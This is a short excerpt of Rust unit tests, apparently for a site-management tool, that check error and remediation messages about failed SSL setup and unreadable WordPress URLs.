        assert!(lines[0].ends_with(cause), "{lines:?}");
        assert_eq!(
            lines[1..],
            ["  Fix openssl, then run: sudo e2sp update example.com --ssl"]
        );
    }

    #[test]
    fn unreadable_urls_are_refused_with_that_cause_only() {
        let text = unreadable_lines("no phar", &site()).join("\n");
        assert!(
            text.starts_with("✗ WordPress URLs not checked: no phar\n"),
            "{text}"
        );
        assert!(
            !text.contains("HTTPS block") && !text.contains("/etc/nginx"),
            "{text}"
        );
    }
}
